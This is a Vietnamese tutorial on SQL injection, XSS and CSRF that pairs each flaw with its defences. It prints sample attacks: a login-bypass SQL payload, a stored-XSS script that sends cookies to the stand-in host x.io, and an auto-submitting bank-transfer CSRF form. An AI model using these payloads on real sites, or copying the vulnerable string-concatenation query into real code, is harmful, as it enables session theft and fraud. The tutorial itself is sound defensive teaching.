**OWASP Top 10** là danh sách các lỗ hổng web phổ biến nhất. Ba lỗi kinh điển bài này đều chung một gốc: **tin vào dữ liệu người dùng gửi lên**.

## 1. SQL Injection

```python
# SAI: nối chuỗi
sql = "SELECT * FROM users WHERE email = '" + email + "' AND pw = '" + pw + "'"
```

Nhập email là `' OR '1'='1' --` thì câu lệnh thành:

```sql
SELECT * FROM users WHERE email = '' OR '1'='1' --' AND pw = '...'
```

Điều kiện luôn đúng, phần kiểm tra mật khẩu bị biến thành chú thích → đăng nhập không cần mật khẩu.

```python
# ĐÚNG: truy vấn tham số hóa
cur.execute("SELECT * FROM users WHERE email = %s", (email,))
```

Dữ liệu được gửi **tách riêng** khỏi câu lệnh nên không bao giờ thành mã SQL. ORM (SQLAlchemy, Django ORM) làm việc này tự động.

## 2. XSS – Cross-Site Scripting

Kẻ tấn công chèn **JavaScript** vào trang mà người khác xem:

```html
<!-- bình luận được hiển thị nguyên văn -->
<script>fetch('//x.io?c=' + document.cookie)</script>
```

Mọi người mở trang bình luận đều chạy script này (XSS lưu trữ).

Phòng chống:
- **Escape đầu ra**: hiển thị `<` thành `&lt;`. React, Vue tự làm khi hiển thị biến; nguy hiểm khi dùng `innerHTML`, `dangerouslySetInnerHTML`.
- Cookie phiên `HttpOnly` để script không đọc được.
- **Content-Security-Policy** chặn script lạ.

## 3. CSRF – Cross-Site Request Forgery

Nạn nhân đang đăng nhập `nganhang.vn` rồi mở trang độc:

```html
<form action="https://nganhang.vn/chuyen-tien" method="POST" id="f">
  <input name="den" value="ke-xau"><input name="so_tien" value="10000000">
</form>
<script>document.getElementById('f').submit()</script>
```

Trình duyệt **tự gửi kèm cookie** của ngân hàng → máy chủ tưởng nạn nhân tự chuyển tiền.

Phòng chống:
- Cookie `SameSite=Lax/Strict`.
- **Token CSRF** ngẫu nhiên trong form, trang khác không biết.
- Xác nhận lại (mật khẩu, OTP) với thao tác nhạy cảm.

## 4. Phân biệt nhanh

| Lỗ hổng | Kẻ tấn công chèn gì | Nhắm vào | Phòng chống chính |
|---|---|---|---|
| SQL Injection | Lệnh SQL | Cơ sở dữ liệu | Truy vấn tham số hóa |
| XSS | JavaScript | Trình duyệt người xem | Escape đầu ra, CSP, HttpOnly |
| CSRF | Request giả mạo | Phiên đăng nhập của nạn nhân | Token CSRF, SameSite |

## Lỗi thường gặp

- Chỉ kiểm tra đầu vào bằng JavaScript ở trình duyệt (bị bỏ qua bằng curl/Postman).
- Nghĩ HTTPS chống được SQL Injection hay XSS.
- Nhầm biện pháp chống XSS với chống CSRF.

## Tóm tắt

- Không tin đầu vào; kiểm tra và xử lý ở **máy chủ**.
- SQLi → tham số hóa; XSS → escape đầu ra; CSRF → token + SameSite.
